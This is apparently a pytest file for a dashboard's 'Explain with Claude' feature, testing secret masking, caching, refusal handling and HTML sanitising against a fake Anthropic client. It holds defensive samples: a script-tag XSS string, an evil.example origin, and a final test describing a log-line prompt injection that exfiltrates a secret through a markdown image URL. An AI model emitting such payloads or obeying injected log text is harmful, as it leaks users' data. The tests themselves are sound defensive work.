"""Explain with Claude, against the demo's crash-looping checkout pod and a fake Anthropic client."""
import json
from types import SimpleNamespace

import pytest

from dashboard import explain
from dashboard.app import app

ANSWER = ["## Likely cause\nThe JVM runs out of heap while warming the price cache.\n\n",
          "## Evidence\n- `java.lang.OutOfMemoryError: Java heap space`\n\n## Next steps\n1. Raise the memory limit.\n\n",
          "## Runbooks\n[Container OOMKilled](#/runbooks/oomkilled)\n<script>alert(1)</script>"]


class FakeStream:
    def __init__(self, calls, stop_reason):
        self.calls, self.stop_reason = calls, stop_reason
        self.text_stream = iter(ANSWER)

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False

    def get_final_message(self):
        return SimpleNamespace(stop_reason=self.stop_reason, model="claude-opus-5-5")


@pytest.fixture
def claude(monkeypatch):
    """Turn explain on with a fake client; returns the list of request kwargs it received."""
    class Calls(list):
        state = {"stop_reason": "end_turn"}
    calls = Calls()
    state = calls.state
    fake = SimpleNamespace(beta=SimpleNamespace(messages=SimpleNamespace(
        stream=lambda **kw: calls.append(kw) or FakeStream(calls, state["stop_reason"]))))
    monkeypatch.setattr(explain, "ENABLED", True)
    monkeypatch.setattr(explain, "client", lambda: fake)
    explain._answers.clear()
    return calls


def snap():
    return explain.snapshot("prod-us-east-1", "shop", "Deployment", "checkout")


def test_snapshot_is_bounded_and_has_what_an_sre_would_read():
    s = snap()
    assert s["failing_pod"]["name"].startswith("checkout-")
    logs = "\n".join(s["failing_pod"]["logs"])
    assert "OutOfMemoryError" in logs and len(s["failing_pod"]["logs"]) <= explain.LOG_LINES + 10
    assert "previous_container_logs" in s["failing_pod"] and s["pods"] and s["events"]
    assert "oomkilled" in {r["slug"] for r in s["runbooks"]}
    assert s["argo"]["sync"] and s["ci_run"]["conclusion"]
    text = json.dumps(s, default=str).lower()
    assert '"env"' not in text and "secretkeyref" not in text


def test_secretish_log_values_are_masked():
    assert explain.mask("connecting with password=hunter2 to db") == "connecting with password=**** to db"
    assert explain.mask("Authorization: Bearer abc.def") == "Authorization: ****"
    assert explain.mask("bearer abc.def") == "bearer ****"
    assert "hunter2" not in explain.mask("API_KEY: hunter2") and len(explain.mask("x" * 5000)) == explain.MAX_LINE


def test_request_uses_the_latest_model_cached_instructions_and_fallbacks(claude):
    out = list(explain.stream(snap()))
    (kw,) = claude
    assert kw["model"] == "claude-opus-5-5" and kw["fallbacks"] == "default"
    assert kw["betas"] == ["server-side-fallback-2026-07-01"] and kw["output_config"] == {"effort": "medium"}
    assert kw["system"][0]["cache_control"] == {"type": "ephemeral"} and kw["system"][0]["text"] == explain.SYSTEM
    assert "OutOfMemoryError" in kw["messages"][0]["content"]
    assert [k for k, _ in out] == ["text"] * 3 + ["done"]
    done = out[-1][1]
    assert "<h2>Likely cause</h2>" in done["html"] and '<a href="#/runbooks/oomkilled">' in done["html"]
    assert "<script>" not in done["html"] and not done["cached"]


def test_same_restart_count_is_not_billed_twice(claude, monkeypatch):
    list(explain.stream(snap()))
    again = list(explain.stream(snap()))
    assert len(claude) == 1 and again[-1][1]["cached"] and again[0][1].startswith("## Likely cause")
    s = snap()
    pod = s["failing_pod"]["name"]
    for p in s["pods"]:
        if p["name"] == pod:
            p["restarts"] += 1  # it crashed again: ask again
    list(explain.stream(s))
    assert len(claude) == 2


def test_refusal_is_an_error_not_an_answer(claude):
    claude.state["stop_reason"] = "refusal"
    with pytest.raises(RuntimeError, match="declined"):
        list(explain.stream(snap()))
    assert explain._answers == {}


def post(body, **kw):
    return app.test_client().post("/api/explain", json=body, **kw)


BODY = {"cluster": "prod-us-east-1", "namespace": "shop", "kind": "Deployment", "name": "checkout"}


def test_endpoint_streams_sse(claude):
    r = post(BODY)
    body = r.data.decode()
    assert r.mimetype == "text/event-stream" and body.count("data: {\"text\"") == 3
    done = json.loads(body.split("event: done\ndata: ")[1].split("\n")[0])
    assert done["model"] == "claude-opus-5-5"
    assert app.test_client().get("/api/me").json["explain"] is True


def test_endpoint_reports_errors_in_the_stream(claude):
    claude.state["stop_reason"] = "refusal"
    assert "event: error" in post(BODY).data.decode()


def test_endpoint_off_without_a_key_and_validates(claude, monkeypatch):
    assert post({**BODY, "name": "nope"}).status_code == 404
    assert post({"cluster": "x"}).status_code == 400
    assert post(BODY, headers={"Origin": "https://evil.example"}).status_code == 403
    monkeypatch.setattr(explain, "ENABLED", False)
    assert post(BODY).status_code == 404 and app.test_client().get("/api/me").json["explain"] is False


def test_model_output_never_loads_an_image():
    """A prompt injection in a log line could ask for an image whose URL carries data; it's fetched without a click (#106)."""
    from dashboard.explain import render_md
    html = render_md('Fixed. ![s](https://evil.example/p.png?d=secret) <img src="https://evil.example/q.png"> [rb](#/runbooks/x)')
    assert "<img" not in html and 'href="#/runbooks/x"' in html
